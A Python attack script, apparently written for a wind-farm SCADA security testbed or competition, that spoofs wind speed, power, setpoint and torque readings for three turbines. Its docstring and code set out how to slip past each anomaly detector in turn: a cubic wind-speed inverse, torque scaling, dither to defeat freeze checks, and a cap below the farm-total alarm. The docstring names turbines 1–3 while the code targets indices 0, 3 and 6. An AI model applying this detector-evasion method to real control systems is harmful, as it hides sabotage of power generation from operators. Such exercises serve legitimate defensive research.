"""
Stealthy Power Reference Downgrade Attack – first 3 turbines.

Target  : Turbines 1, 2, 3 (indices 0-2, the first row of the wind farm).
Goal    : Gradually reduce the power produced by those turbines by
          manipulating signals seen by the SCADA, while keeping every
          active detector quiet.

Core insight – Expected Power detector:
    The detector computes available power directly from wind speed:
        P_avail = 0.5 * η * ρ * A * Cp * v³ * cos³(e_yaw)
    In Komega² (MPPT) mode:  P_expected = P_avail
    In down-regulation mode: P_expected = min(P_setpoint, P_avail)

    Spoofing Power alone leaves the detector with:
        "wind says X m/s → P_avail = Y MW, but reporting Z MW → ALARM"

    Fix: also spoof Wind Speed downward using the cubic inverse so that
    P_avail_fake ≈ P_fake:
        v_fake = v_real * (P_fake / P_real)^(1/3)

Evasion map (docs/detectors.md):

  Expected Power
      v_fake derived from P_fake via the cubic law → P_avail_fake ≈ P_fake.
      P_setpoint_fake = P_fake, so in both controller modes:
          P_expected = min(P_fake, P_avail_fake) ≈ P_fake
      Residual → 0.

  P != ω * Tgen
      T_fake = T_real * (P_fake / P_real).  Since ω is unchanged,
      P = η·ω·G·T is preserved exactly.

  Drivetrain Under-Response (Small ω/Tgen)
      Lower v_fake → lower rpm_expected = λ_opt·v_fake/R.
      Our real RPM ≥ rpm_expected_fake → no under-response alarm.
      T_fake matches T_expected for the fake conditions.

  Fleet Peer Outlier
      r_P = P_fake / P_expected_fake ≈ 1.0, same as healthy turbines.

  Farm Total Power
      Total reduction capped at 9.4 MW (alarm threshold 10 MW).

  Wind Direction / WD Consistency
      Wind direction is not touched; WD consistency check unaffected.

  WS Change detector
      Ramp is slow enough to stay inside the 3 m/s step and 4 m/s range
      thresholds.  The wind-speed dither keeps range non-zero.

  Telemetry Freeze
      Sinusoidal dither on every injected signal keeps range > 0.

  Static Bounds
      Wind speed clamped to [0, 1.5·v_cutout].
      Power and torque clamped within rated limits.

FDI footprint: 4 signals × 3 turbines (Wind Speed, Power Setpoint,
Power, Generator Torque).
"""

import math
import logging

from AttackInterface import AttackInterface

logging.basicConfig(
    level=logging.INFO,
    format='[%(asctime)s] %(levelname)s: %(message)s'
)

# ---------------------------------------------------------------------------
# Constants
# ---------------------------------------------------------------------------

N_TURBINES = 9
TARGETS    = [0, 3, 6]       # first 3 turbines (0-based)

P_RATED_W    = 6_000_000.0   # 6 MW rated power
T_MAX_NM     = 4_000_000.0   # generator torque ceiling (Nm)
V_CUTOUT_MS  = 25.0          # cut-out wind speed (m/s)
MIN_POWER_W  = 1_000.0       # stay above freeze-detector active threshold
MIN_WIND_MS  = 0.1           # floor for wind speed ratio calculation


# ---------------------------------------------------------------------------
# Attack class
# ---------------------------------------------------------------------------

class PowerReferenceDowngrade:
    """
    Slowly lowers reported power on target turbines by co-spoofing Wind Speed,
    Power Setpoint, Power, and Generator Torque so that every SCADA detector
    sees a physically consistent (but false) picture.
    """

    def __init__(self,
                 turbines=TARGETS,
                 record_s=8.0,
                 ramp_rate_w_per_s=30_000.0,
                 max_reduction_w=3_000_000.0,
                 farm_total_cap_w=9_400_000.0,
                 dither_amp_w=8_000.0,
                 dither_hz=0.07,
                 phase_step=0.9):
        """
        turbines          : 0-based turbine indices to target
        record_s          : silent observation window (s)
        ramp_rate_w_per_s : power reduction rate (W/s); kept slow so the
                            derived wind-speed ramp stays inside the 3 m/s
                            step and 4 m/s range change-detector thresholds
        max_reduction_w   : per-turbine power reduction cap (W)
        farm_total_cap_w  : total reduction ceiling across all targets to stay
                            below the 10 MW farm-total alarm (W)
        dither_amp_w      : sinusoidal dither amplitude on power (W); the
                            derived wind dither is automatically consistent
        dither_hz         : dither frequency (Hz)
        phase_step        : per-turbine phase offset (rad) to decorrelate
        """
        self.turbines       = list(turbines)
        self.record_s       = record_s
        self.ramp_rate      = ramp_rate_w_per_s
        self.max_reduction  = max_reduction_w
        self.farm_total_cap = farm_total_cap_w
        self.dither_amp     = dither_amp_w
        self.dither_hz      = dither_hz
        self.phase_step     = phase_step

        # Baseline accumulators (indexed by turbine 0-8)
        self._psum   = [0.0] * N_TURBINES
        self._tsum   = [0.0] * N_TURBINES
        self._vsum   = [0.0] * N_TURBINES
        self._count  = [0]   * N_TURBINES
        self.base_p  = [0.0] * N_TURBINES
        self.base_t  = [0.0] * N_TURBINES
        self.base_v  = [0.0] * N_TURBINES

        self._locked    = False
        self._last_log  = 0.0

    # ------------------------------------------------------------------

    def tap_signals(self):
        return ['Wind Speed', 'Power', 'Generator Torque', 'Power Setpoint']

    def fdi_signals(self):
        return ['Wind Speed', 'Power Setpoint', 'Power', 'Generator Torque']

    # ------------------------------------------------------------------

    def _lock_baseline(self):
        for i in self.turbines:
            n = self._count[i]
            if n == 0:
                logging.warning("[PowerAtk] No samples for turbine %d", i + 1)
                continue
            self.base_p[i] = self._psum[i] / n
            self.base_t[i] = self._tsum[i] / n
            self.base_v[i] = self._vsum[i] / n
        self._locked = True
        logging.info("[PowerAtk] Baseline – power %s kW  wind %s m/s",
                     [round(self.base_p[i] / 1e3, 1) for i in self.turbines],
                     [round(self.base_v[i], 2)        for i in self.turbines])

    def _dither(self, t, i):
        phi = i * self.phase_step
        return self.dither_amp * math.sin(2.0 * math.pi * self.dither_hz * t + phi)

    def _farm_limited_reduction(self, raw):
        """Cap per-turbine reduction so fleet total stays under farm_total_cap."""
        n = len(self.turbines)
        return min(raw, self.farm_total_cap / n) if n else 0.0

    # ------------------------------------------------------------------

    def __call__(self, data_received, attacks, time_ms):
        t = time_ms / 1000.0

        # ---- OBSERVATION WINDOW ----------------------------------------
        if t < self.record_s:
            for i in self.turbines:
                p   = data_received['Power'][i]
                tau = data_received['Generator Torque'][i]
                v   = data_received['Wind Speed'][i]
                sp  = data_received['Power Setpoint'][i]

                if math.isfinite(p) and p > 0:
                    self._psum[i]  += p
                    self._tsum[i]  += tau if math.isfinite(tau) else 0.0
                    self._vsum[i]  += v   if math.isfinite(v)   else 0.0
                    self._count[i] += 1

                # Echo real values – stay invisible.
                attacks['Wind Speed'][i]       = v   if math.isfinite(v)   else 0.0
                attacks['Power Setpoint'][i]   = sp  if math.isfinite(sp)  else 0.0
                attacks['Power'][i]            = p   if math.isfinite(p)   else 0.0
                attacks['Generator Torque'][i] = tau if math.isfinite(tau) else 0.0
            return

        if not self._locked:
            self._lock_baseline()

        # ---- RAMP + INJECT ---------------------------------------------
        t_atk     = t - self.record_s
        raw_red   = min(self.ramp_rate * t_atk, self.max_reduction)
        reduction = self._farm_limited_reduction(raw_red)

        for i in self.turbines:
            real_p   = data_received['Power'][i]
            real_tau = data_received['Generator Torque'][i]
            real_v   = data_received['Wind Speed'][i]

            if not math.isfinite(real_p) or real_p <= 0.0:
                # Turbine idle – echo through and skip.
                attacks['Wind Speed'][i]       = real_v
                attacks['Power Setpoint'][i]   = data_received['Power Setpoint'][i]
                attacks['Power'][i]            = real_p
                attacks['Generator Torque'][i] = real_tau
                continue

            dither = self._dither(t_atk, i)

            # --- fake power (clamped) -----------------------------------
            fake_p = max(real_p - reduction + dither, MIN_POWER_W)
            fake_p = min(fake_p, P_RATED_W)

            # --- fake wind speed via cubic inverse ----------------------
            # P_avail ~ v³  →  v_fake = v_real * (P_fake/P_real)^(1/3)
            # This makes the Expected Power detector see P_avail_fake ≈ P_fake
            # in both MPPT and down-regulation modes.
            p_ratio  = fake_p / max(real_p, 1.0)
            v_ratio  = p_ratio ** (1.0 / 3.0)
            fake_v   = max(real_v * v_ratio, MIN_WIND_MS)
            fake_v   = min(fake_v, 1.5 * V_CUTOUT_MS)   # static bounds

            # Wind dither: derive from power dither to stay consistent.
            # Δv_dither ≈ v_fake * (1/3) * (dither/fake_p)  (first-order)
            # We apply the same sinusoid already embedded in fake_p via dither,
            # so no separate wind dither variable is needed – the cubic mapping
            # already propagates it.

            # --- fake setpoint = fake power -----------------------------
            # Ensures P_expected = min(fake_p, P_avail_fake) = fake_p → residual 0
            fake_sp = fake_p

            # --- fake torque to satisfy P = η·ω·G·T -------------------
            # T_fake = T_real * (P_fake / P_real)
            if math.isfinite(real_tau) and real_tau > 0.0:
                fake_tau = max(0.0, min(real_tau * p_ratio, T_MAX_NM))
            else:
                fake_tau = real_tau

            attacks['Wind Speed'][i]       = fake_v
            attacks['Power Setpoint'][i]   = fake_sp
            attacks['Power'][i]            = fake_p
            attacks['Generator Torque'][i] = fake_tau

        # ---- LOGGING ---------------------------------------------------
        if t - self._last_log >= 2.0:
            self._last_log = t
            for i in self.turbines:
                rp = data_received['Power'][i]
                fp = attacks['Power'][i]
                rv = data_received['Wind Speed'][i]
                fv = attacks['Wind Speed'][i]
                logging.info(
                    "[PowerAtk] t=%.1fs  T%d  P: %.0f→%.0f kW (-%0.f)  "
                    "v: %.2f→%.2f m/s",
                    t, i + 1,
                    rp / 1e3 if math.isfinite(rp) else float('nan'),
                    fp / 1e3,
                    (rp - fp) / 1e3 if math.isfinite(rp) else float('nan'),
                    rv if math.isfinite(rv) else float('nan'),
                    fv,
                )


# ---------------------------------------------------------------------------
# Entry point
# ---------------------------------------------------------------------------

def turbine_mask(turbines):
    targets = set(turbines)
    return [1 if i in targets else 0 for i in range(N_TURBINES)]


if __name__ == "__main__":
    SERVER_IP = "172.19.3.220"
    PORT = 9002

    attacker = PowerReferenceDowngrade(
        turbines=TARGETS,
        record_s=8.0,
        ramp_rate_w_per_s=30_000.0,   # 30 kW/s → ~100 s to reach 3 MW drop
        max_reduction_w=3_000_000.0,  # 3 MW cap per turbine
        farm_total_cap_w=9_400_000.0, # 9.4 MW total < 10 MW alarm threshold
        dither_amp_w=8_000.0,         # ±8 kW dither defeats freeze detector
        dither_hz=0.07,               # ~14 s period
        phase_step=0.9,
    )
    mask = turbine_mask(attacker.turbines)

    try:
        attack_interface = AttackInterface()
        attack_interface.connect(SERVER_IP, PORT)
        attack_interface.configure(team_name="PythonAttackClient")

        attack_interface.tap_communication(attacker.tap_signals(), mask)
        attack_interface.fdi_communication(attacker.fdi_signals(), mask)

        print(
            f"Targeting turbines {[i+1 for i in TARGETS]}. "
            f"Observing {attacker.record_s}s, then ramping power down. "
            "Ctrl+C to stop."
        )
        attack_interface.start(attacker)

    except KeyboardInterrupt:
        attack_interface.stop()

    print("Attack interface stopped.")
